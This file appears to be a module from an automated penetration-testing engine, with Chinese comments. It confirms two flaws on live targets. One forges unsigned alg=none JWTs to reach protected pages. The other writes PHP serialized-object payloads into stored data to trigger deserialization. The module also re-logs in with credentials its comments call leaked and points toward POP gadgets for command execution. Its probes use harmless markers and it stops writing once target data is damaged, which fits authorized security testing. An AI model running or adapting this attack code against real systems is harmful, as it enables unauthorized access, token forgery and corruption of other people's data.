def confirm_jwt(client: Any, url: str, token: str, *, header: str = "Authorization",
                scheme: str = "Bearer ", protected_url: str = "",
                session: str = "", timeout: float = 15.0) -> Dict[str, Any]:
    """JWT 弱校验判据：alg=none 重签后能访问受保护页（原 token/匿名访问失败）才确认。"""
    if not url or not token:
        return {"ok": False, "error": "url/token 为空", "verdict": INCONCLUSIVE}
    parsed = _jwt_parts(token)
    if not parsed:
        return _result(INCONCLUSIVE, vuln_type="JWT", url=url, param="token",
                       probe="token 不是 JWT（或段数不足），跳过")
    head, payload = parsed
    none_token = f"{_b64url(bytes(__import__('json').dumps({'alg': 'none', 'typ': 'JWT'}), 'utf-8'))}."                  f"{_b64url(bytes(__import__('json').dumps(payload), 'utf-8'))}."
    target = protected_url or url
    mk = _unique_marker("jwt")
    hdrs = lambda tok: {header: f"{scheme}{tok}", "X-Probe": mk}  # noqa: E731
    anon = _send(client, "GET", target, session, timeout)
    orig = _send(client, "GET", target, session, timeout, headers=hdrs(token))
    forged = _send(client, "GET", target, session, timeout, headers=hdrs(none_token))
    rows = [{"variant": "anon", "status": _status(anon), "len": _len(anon)},
            {"variant": "orig", "status": _status(orig), "len": _len(orig)},
            {"variant": "alg=none", "status": _status(forged), "len": _len(forged),
             "same": _same(orig, forged)}]
    ok_forged = _status(forged) < 400 and not _looks_like_login(_text(forged))
    ok_orig = _status(orig) < 400 and not _looks_like_login(_text(orig))
    ok_anon = _status(anon) < 400 and not _looks_like_login(_text(anon))
    if ok_forged and (not ok_orig or not ok_anon):
        return _result(CONFIRMED, vuln_type="JWT", url=target, param=header,
                       evidence=f"alg=none 重签后访问 {target} 返回 {_status(forged)}"
                                f"（原 token {_status(orig)} / 匿名 {_status(anon)}）",
                       probe="已确认：服务端未校验签名（alg=none 被接受）", rows=rows)
    if not ok_forged:
        return _result(REFUTED, vuln_type="JWT", url=target, param=header,
                       probe=f"alg=none 被拒绝（{_status(forged)}），签名校验生效", rows=rows)
    return _result(INCONCLUSIVE, vuln_type="JWT", url=target, param=header,
                   probe="alg=none 返回与正常 token 相同，无法区分是否校验签名；"
                         "需换弱密钥爆破或改 claim 验证", rows=rows)


# ── 存储型反序列化 ──────────────────────────────────────────────────────────
_DESER_ERROR_RE = re.compile(
    r"(unserialize\(|ErrorException|__PHP_Incomplete_Class|Cannot access property|"
    r"Notice:\s*Undefined property|Fatal error)", re.I)


def _deser_body(mode: str, marker: str) -> str:
    """按模式生成探针载荷；默认对象探针带一个标记属性。"""
    mode = str(mode or "object").strip().lower()
    if mode == "marker":
        return marker
    if mode in ("php_string", "string", "serialized_string"):
        return f's:{len(marker)}:"{marker}";'
    return f'O:8:"stdClass":1:{{s:1:"m";s:{len(marker)}:"{marker}";}}'


def _deser_body_from_baseline(mode: str, marker: str, baseline_text: str) -> str:
    """按基线响应的行结构生成对象探针。

    存储型反序列化的读端通常会把对象字段直接渲染到 JSON 里。若只写一个
    随便命名的属性，读端取 id/name/... 时会先报错，反而观察不到标记。
    这里从基线 JSON 推断字段名，把标记放进第一个字符串字段——不指定任何
    产品字段名，字段来自目标自己的响应。
    """
    mode_l = str(mode or "object").strip().lower()
    if mode_l in ("marker", "php_string", "string", "serialized_string"):
        return _deser_body(mode, marker)
    rec = None
    try:
        data = json.loads(str(baseline_text or ""))
    except Exception:  # noqa: BLE001
        return _deser_body(mode, marker)
    if isinstance(data, dict):
        for key in ("data", "list", "rows", "items", "result"):
            val = data.get(key)
            if isinstance(val, list) and val and isinstance(val[0], dict):
                rec = val[0]
                break
        if rec is None and data and all(not isinstance(v, (list, dict)) for v in data.values()):
            rec = data
    elif isinstance(data, list) and data and isinstance(data[0], dict):
        rec = data[0]
    if not isinstance(rec, dict) or not rec:
        return _deser_body(mode, marker)

    parts: List[str] = []
    used_marker = False
    for key, val in rec.items():
        kname = str(key)
        if isinstance(val, bool):
            sval = f"b:{1 if val else 0}"
        elif isinstance(val, (int, float)):
            sval = f"i:{int(val)}"
        else:
            text = str(marker) if not used_marker else ("" if val is None else str(val))
            if not used_marker:
                used_marker = True
            sval = f's:{len(text.encode("utf-8"))}:"{text}"'
        parts.append(f's:{len(kname.encode("utf-8"))}:"{kname}";{sval};')
    return 'O:8:"stdClass":%d:{%s}' % (len(parts), "".join(parts))


def _relogin(client: Any, login_url: str, username: str, password: str,
             session: str = "auth", timeout: float = 20.0) -> Dict[str, Any]:
    """确证前自愈登录：用已知凭据在同一 session 上重建会话。

    2026-12-13 实测 24706：确定性登录 200“登陆成功”，但几十秒后 confirm 的
    触发端又回 302——会话在并发任务/多 profile 之间丢失。与其判 session_missing
    让整条链停摆，不如带凭据重登一次再判。JSON 接口用 json_body，表单用 data。
    """
    out: Dict[str, Any] = {"ok": False, "status": 0, "login_url": str(login_url or ""),
                           "cookies": []}
    if not login_url or not username:
        return out
    body = {"username": str(username), "password": str(password or "")}
    try:
        if "/api/" in str(login_url).lower():
            post = client.request("POST", login_url, json_body=body,
                                  session=str(session or "auth"), follow=False,
                                  timeout=float(timeout or 20.0))
        else:
            post = client.request("POST", login_url, data=body,
                                  session=str(session or "auth"), follow=False,
                                  timeout=float(timeout or 20.0))
    except Exception as e:  # noqa: BLE001
        out["error"] = str(e)[:120]
        return out
    if not isinstance(post, dict):
        return out
    status = int(post.get("status") or 0)
    text = str(post.get("text") or "")[:2000]
    out.update(status=status, cookies=list(post.get("set_cookies") or []))
    out["ok"] = bool(status in (200, 302) and (
        "登陆成功" in text or "登录成功" in text
        or '"code":200' in text.replace(" ", "") or status == 302))
    return out


def _widen_paged_read(client: Any, url: str, session: str, timeout: float,
                      text: str) -> Optional[Tuple[str, Dict[str, Any]]]:
    """列表接口默认分页（如 ThinkPHP 的 page/limit=10）：新写入的行被截在页外，
    标记/命令输出看不到，会把 confirmed 误判成 inconclusive。

    响应是 JSON 且含 count/total 大于当前列表长度时，用 limit=<count+20> 重读一次；
    只有内容确实变多才采用，避免污染非分页接口。
    """
    if "limit=" in url or not text:
        return None
    try:
        obj = json.loads(text)
    except Exception:  # noqa: BLE001
        return None
    if not isinstance(obj, dict):
        return None
    items = next((obj[k] for k in ("data", "rows", "list", "items")
                  if isinstance(obj.get(k), list)), None)
    total = obj.get("count") or obj.get("total") or obj.get("total_count")
    try:
        total = int(total)
    except Exception:  # noqa: BLE001
        return None
    if items is None or total <= len(items):
        return None
    sep = "&" if "?" in url else "?"
    wide_url = f"{url}{sep}limit={total + 20}"
    resp = _send(client, "GET", wide_url, session, timeout)
    if _len(resp) <= len(text):
        return None
    return wide_url, resp


def confirm_deser(client: Any, url: str, param: str = "", *,
                  write_url: str = "", write_param: str = "data",
                  method: str = "POST", session: str = "",
                  payload: str = "", mode: str = "object", marker: str = "",
                  username: str = "", password: str = "",
                  login_url: str = "", freeze: bool = False,
                  timeout: float = 20.0) -> Dict[str, Any]:
    """存储型反序列化判据：基线 → 写入 → 回读 → 触发对比。

    判定（不把 500 当证据）：
    - 读取响应出现写入载荷里的独有标记 → confirmed（数据被反序列化读取）
    - 读取响应出现反序列化错误特征（unserialize/ErrorException/...）→ confirmed(weak)
    - 写入回显但读取无标记 → inconclusive（只证明写入，不证明触发）
    - 写入后读取与基线一致 → refuted
    - 只有状态/长度变化、无标记无错误 → inconclusive(trigger_suspected)
    """
    if not url:
        return {"ok": False, "error": "url 为空", "verdict": INCONCLUSIVE}
    # 二段式保护：触发端一旦被写脏（基线不可用），后续任何写入都只会加深损坏。
    # 由 planner.store_dirty 经子代理传进来，这里直接拒绝、不发写请求。
    if freeze:
        logger.info("confirm_deser_frozen", url=str(url)[:110])
        return _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                       evidence="触发端已被写脏（读取基线 5xx/不可解析），写链已冻结，"
                                "本次未执行写入",
                       probe="停止写入，转只读链（文件读取/已得回显）或重置目标数据后再测",
                       precondition="store_dirty_frozen",
                       next_step="不要继续写库：用只读手段取证，或让目标重置后重测")
    pre = preflight(client, url, session)
    # 会话可能在并发任务里丢了（24706 实测）：有泄露凭据就同一 session 重登
    # 一次再判，别把“会话暂时失效”写成“反序列化不存在”。
    if (not pre.get("ok") and username
            and str(pre.get("precondition") or "") in (PRECONDITION_SESSION, PRECONDITION_LOGIN)):
        _lg = _relogin(client, login_url, username, password, session or "auth", timeout)
        logger.info("confirm_deser_relogin", url=str(url)[:100],
                    login_url=str(login_url)[:100], status=_lg.get("status"),
                    cookies=_lg.get("cookies"), ok=_lg.get("ok"))
        if _lg.get("ok"):
            pre = preflight(client, url, session)
    # 触发端本身就可能 500（历史脏数据/反序列化失败），这不是“打不动”：
    # 只要读取端有响应，就用基线与写入后对比；其余前置条件（不可达/登录/会话）仍拦截。
    if not pre.get("ok") and str(pre.get("precondition") or "") != PRECONDITION_HTTP_ERROR:
        logger.info("confirm_deser_preflight_failed", url=str(url)[:110],
                    session=str(session or "-")[:40], status=pre.get("status"),
                    reason=str(pre.get("precondition") or ""))
        return _blocked("反序列化", pre, url, param)

    wp = str(write_param or "data")
    target_write = str(write_url or url)
    mk = str(marker or _unique_marker("deser"))
    rows: List[Dict[str, Any]] = []

    base = _send(client, "GET", url, session, timeout)
    # 列表默认分页时，新写入的行会被截在页外（24310 实测 count=13 只回 10 行），
    # 标记看不到会把 confirmed 误判成 inconclusive；先按总数放大一页再对比。
    wide = _widen_paged_read(client, url, session, timeout, _text(base))
    if wide:
        url, base = wide[0], wide[1]
        logger.info("confirm_deser_paged_read", url=url[:120], len=_len(base))
    rows.append({"stage": "baseline", "url": url, "status": _status(base),
                 "len": _len(base), "digest": _digest(base)})
    body = str(payload or _deser_body_from_baseline(mode, mk, _text(base)))

    write = _send(client, method or "POST", target_write, session, timeout,
                  data={wp: body})
    rows.append({"stage": "write", "url": target_write, "status": _status(write),
                 "len": _len(write), "error": str(write.get("error") or "")[:120]})
    if not write.get("ok") and _status(write) == 0:
        return _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                       evidence=f"写入失败：{str(write.get('error'))[:120]}",
                       probe="写入端不可达，未执行回读/触发", rows=rows,
                       next_step="确认写入接口、参数名与所需会话后重试")

    read = _send(client, "GET", url, session, timeout)
    rows.append({"stage": "read", "url": url, "status": _status(read),
                 "len": _len(read), "digest": _digest(read)})
    rtext = _text(read)
    # 写后完整性：基线可读、写后 5xx/不再可解析 → 表被写脏，调用方据此冻结写链
    damage = _store_integrity(base, read)

    def _flag_damage(res: Dict[str, Any]) -> Dict[str, Any]:
        if damage.get("damaged"):
            res["store_damaged"] = True
            res["evidence"] = f"{res.get('evidence') or ''}；但{damage.get('evidence')}"
        return res

    if mk and mk in rtext:
        return _flag_damage(_result(
            CONFIRMED, vuln_type="反序列化", url=url, param=param,
            evidence=f"写入载荷中的标记 `{mk}` 出现在读取响应里"
                     f"（{_status(read)}/{_len(read)}B）",
            probe="已确认：存储的数据被服务端读取并反序列化（回显标记）",
            rows=rows))
    hit = _DESER_ERROR_RE.search(rtext)
    if hit:
        return _flag_damage(_result(
            CONFIRMED, vuln_type="反序列化", url=url, param=param,
            evidence=f"写入后读取响应出现反序列化错误特征"
                     f"（{_status(read)}/{_len(read)}B）：{hit.group(0)}",
            probe="已确认：反序列化路径被触发（错误特征）；命令执行未证明",
            rows=rows, weak=True,
            next_step="用 POP gadget（__destruct/call_user_func 等）替换对象探针，"
                      "验证命令执行与回显"))
    if mk and mk in _text(write):
        return _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                       evidence=f"写入响应回显了载荷标记，但读取端未出现"
                                f"（{_status(read)}/{_len(read)}B）",
                       probe="仅证明写入回显，不能证明反序列化触发", rows=rows, weak=True,
                       next_step="找到真正读取该数据行的触发端点后再测")
    if damage.get("damaged"):
        # 基线本来是好的，写完变坏了：这是我们自己造成的破坏，必须立刻停手。
        res = _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                      evidence=str(damage.get("evidence") or "触发端基线不可用"),
                      probe="写入破坏了触发端基线；本次结果不能证明也不能排除反序列化",
                      rows=rows, precondition="store_damaged",
                      next_step="冻结所有存储型写入，转只读链取证；数据表需重置后才能继续测")
        res["store_damaged"] = True
        return res
    # 读取端/写入端都停在登录跳转时，“无差异”只是没进业务逻辑，不能判死。
    if (_status(base) in (301, 302, 303, 307, 308)
            and _len(base) < 80 and _len(read) < 80):
        return _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                       evidence=f"读取端与写入端都返回跳转（{_status(base)}/{_len(base)}B → "
                                f"{_status(read)}/{_len(read)}B），可能未登录",
                       probe="没有进入业务逻辑，本次结果不能证明反序列化不可用",
                       rows=rows, precondition=PRECONDITION_LOGIN,
                       next_step="先登录拿到有效会话再重试写入+触发（写入/读取接口通常都要鉴权）")
    if _same(base, read):
        if _status(base) >= 400:
            # 触发端基线就失败（脏数据/表结构/权限），写入前后都一样，无法观察反序列化。
            # 这既不能证明也不能否定漏洞，必须显式标记为基线异常而不是“已排除”。
            return _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                           evidence=f"触发端基线即 {_status(base)}/{_len(base)}B，"
                                    f"写入后读取无变化，无法观察反序列化效果",
                           probe="触发端当前不可用（基线错误），本次结果不能作为排除依据",
                           rows=rows, precondition="baseline_error",
                           next_step="清理/重置数据表或换一个可正常读取的触发端后重测")
        return _result(REFUTED, vuln_type="反序列化", url=url, param=param,
                       evidence=f"写入后读取与基线一致（{_status(read)}/{_len(read)}B）",
                       probe="未观察到触发：读取结果与写入前无差异", rows=rows,
                       next_step="换触发端（读取该数据的列表/详情接口）或换写入字段")
    return _result(INCONCLUSIVE, vuln_type="反序列化", url=url, param=param,
                   evidence=(f"写入后读取变化（基线 {_status(base)}/{_len(base)}B → "
                             f"{_status(read)}/{_len(read)}B），但无标记/错误特征"),
                   probe="疑似触发：状态或长度变化，需 POP gadget 复核",
                   rows=rows, next_step="换 POP gadget 载荷重测，并对比命令输出")


# ── 渲染与报告 ──────────────────────────────────────────────────────────────
def render(result: Dict[str, Any]) -> str:
    if not isinstance(result, dict):
        return "确证失败：结果格式异常"
    if not result.get("ok"):
        return f"确证失败：{str(result.get('error'))[:160]}"
    verdict = str(result.get("verdict") or "")
    label = {CONFIRMED: "✅ 已确认", REFUTED: "❌ 已排除", INCONCLUSIVE: "❔ 无定论"}.get(verdict, verdict)
    lines = [f"━━━ 确证结果：{label}（{result.get('vuln_type') or ''}）━━━",
             f"- 目标: {result.get('url')}"
             + (f" 参数: {result.get('param')}" if result.get("param") else "")]
    if result.get("evidence"):
        lines.append(f"- 证据: {str(result.get('evidence'))[:400]}")
    if result.get("probe"):
        lines.append(f"- 判定: {result.get('probe')}")
    if result.get("next_step"):
        lines.append(f"- 下一步: {result.get('next_step')}")
    return "\n".join(lines)[:1600]


def as_vuln(result: Dict[str, Any], round_no: int = 0) -> Optional[Dict[str, Any]]:
    """confirmed → 可以直接进 planner.confirmed_vulns 的条目。"""
    if not isinstance(result, dict) or result.get("verdict") != CONFIRMED:
        return None
    return {
        "vuln_type": str(result.get("vuln_type") or "漏洞"),
        "proof_brief": str(result.get("evidence") or result.get("probe") or "")[:500],
        "evidence": str(result.get("evidence") or "")[:1200],
        "url": str(result.get("url") or ""),
        "param": str(result.get("param") or ""),
        "round": int(round_no or 0),
        "source": "confirm_engine",
        "weak": bool(result.get("weak")),
    }
